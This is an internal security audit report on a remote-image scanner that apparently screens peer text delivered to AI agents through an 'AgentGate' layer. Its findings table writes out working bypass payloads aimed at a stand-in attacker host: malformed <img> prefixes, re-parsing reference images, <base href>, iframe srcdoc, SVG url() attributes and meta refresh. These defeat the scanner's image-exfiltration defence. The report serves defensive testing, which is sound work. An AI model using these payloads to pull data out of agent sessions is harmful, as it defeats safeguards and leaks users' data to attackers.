# AUDIT-20: governance-g1 @ b1ffae3 (Round 20 Independent Audit)

Authorized internal security audit for Darren (Pinchloaf). Local only: no push, no live RPC broadcasts, no keys, no model downloads.
Branch `audit-20` (worktree `/workspace/cod-work/audit20/wt`), branched from `governance-g1` at `b1ffae3`. Review only: production source unchanged.

**Verdict: NOT CLEAN (3 Medium findings in `node/src/remote-image.js`; clean-round counter stays at 0).**

## Round 19 fix verification

- **A19-01 fix holds.** markdown-it confirms rendering and the scanner detects + neutralizes: multi-line labels in block quotes (`> [a\n> b]:`), nested (`> >`), list + block quote (`- >`), lazy continuation (`> [a\nb]:`), list items (indented and lazy continuation), ordered lists, usage inside a block quote, full references, tab after `>`, and LF / CRLF / CR-only endings. Label-hash parity holds (all matched).
- **A18-02 still holds:** escaped `\>` in inline and definition angle destinations detected.
- **A19-02 fix holds for the constructs it targeted:** `<image>`, SVG `<image>`/`<feImage>`/`<use>`, `<source srcset>`, `<input type=image>`, `<video poster>`/`src`, `background=` on body/table/td, `style=` and `<style>` with `url()`, `image-set()`, `@import`, `@font-face src`, `cursor:url()`, `<iframe src>`, `<object>`, `<embed>`, `<link rel=preload>`. Checked constructs that do not load: `<noscript>` content (scripting enabled, Chrome did not fetch), `<input src>` without `type=image`, SVG `filter="url(remote)"` (Chrome did not fetch).
- **Performance:** 1 MiB inputs, detection + neutralization: many `<div>` tags 2.6 s, unclosed `<style>` 30 ms, unclosed `<noscript>` 24 ms, CSS comments 55 ms, `image-set(` 18 ms, block-quote label lines 1 ms, `<`/`![` mix 158 ms, srcset commas 9 ms, many attributes 65 ms, unclosed quote 10 ms. Linear.
- **Gaps left:** A20-01..A20-03 below.

## Findings

| ID | Severity | Title | Impact | PoC |
|---|---|---|---|---|
| **A20-01** | **Medium** | A bogus tag start makes `parseTag()` swallow a following live `<img>` | `<im<img src="https://attacker/...">g src="x">`, `<im <img ...>`, `<x"<img ...>`, `<im=x <img ...>`, `<im/<img ...>`: the scanner starts a tag at the first `<`, and its attribute scan runs past the inner `<img` to the next `>`, so the inner tag is never examined. CommonMark / markdown-it does not accept the bogus prefix as HTML and escapes it as text, leaving the inner `<img>` live. `hasRemoteImage` is false, neutralization is a no-op, and `AgentGate.call(run_job)` returns the text verbatim with no `remote_image` flag and no taint. Headless Chrome (markdown-it `html: true` output) fetched the attacker URL for all five variants, before and after neutralization. | `node/test/audit20/a20-remote-image-bypasses.test.js` (A20-01) |
| **A20-02** | **Medium** | Neutralization output re-parses into a live remote image | `!<img src="https://attacker/...?i=1">[x]` followed by `[x]: https://attacker/...`: the remote `<img>` is detected and replaced by `[html image removed]`, producing `![html image removed][x]`, a shortcut reference image that resolves to the remote definition. The delivered text renders `<img src="https://attacker/...">` (markdown-it and Chrome confirmed on the neutralized output). `!<style>@import "https://...";</style>[x]` works the same way. The session is tainted (the inner image was seen), but the image-exfiltration neutralization is defeated; one pass is not idempotent. | same file (A20-02) |
| **A20-03** | **Medium** | Other remote loads still not scanned | Delivered verbatim, no flag, no taint; Chrome fetched the attacker host for each: `<base href="https://attacker/"><img src="pixel.png">` (relative image resolves to the attacker's host; `base` href is explicitly not treated as a resource), `<iframe srcdoc="&lt;img src='https://attacker/...'&gt;">` (srcdoc is entity-decoded and parsed as a document), SVG presentation attributes `fill="url(https://...)"`, `mask="url(https://...)"`, `clip-path="url(https://...)"` (only `style=`/`<style>` CSS is scanned), and SVG `<script href="https://...">`. `<meta http-equiv=refresh content="0;url=https://...">` also navigates to the attacker URL; it is a navigation rather than an image load and is listed for completeness. | same file (A20-03) |

Suggested direction for fixes: make the tag scanner stop (or restart) at a `<` inside a tag the way the HTML tokenizer / CommonMark HTML grammar does; iterate neutralization to a fixpoint (bounded) or make replacement text unable to form `![` with following text; treat `<base href>`, `srcdoc`, SVG `url()` presentation attributes and SVG `<script href>` as remote loads; or neutralize raw HTML in peer text wholesale.

## Boundary sweep

- `0aae9cd..b1ffae3` changes only `node/src/remote-image.js`, its tests and docs. Governance contracts (`contracts/src/gov/`: Governor, ReviewerBook, ParamRegistry, ReleaseRegistry, StakeSnapshot, Timelock), core market contracts (JobEscrow, JobEscrowV2, EscrowDisputes, VerdictAppeals, ProviderRegistry, PeerKeyVerifier), governance node / sandbox / hunter / adopter, worker and P2P layers are unchanged since the earlier rounds that reviewed them; Forge and the Node suites pass. No new findings there.
- AgentGate / MCP: findings are all in the shared remote-image scanner, reproduced end to end through `AgentGate.call(run_job)`.

## Verification suites on b1ffae3
- Forge (`forge test --summary`): 753 passed, 0 failed, 0 skipped.
- Node audit suite (`node --test test/audit*/*.test.js test/audit8-fixes.test.js`): baseline 87 tests, 86 passed, 0 failed, 1 skipped (opt-in `A5_SLOW=1`); with the 4 Round 20 PoC tests: 91 tests, 90 passed, 0 failed, 1 skipped.
- `node` `npm test`: 348 tests, 342 passed, 0 failed, 5 skipped.
- root `npm test`: 129 tests, 128 passed, 0 failed, 1 skipped.
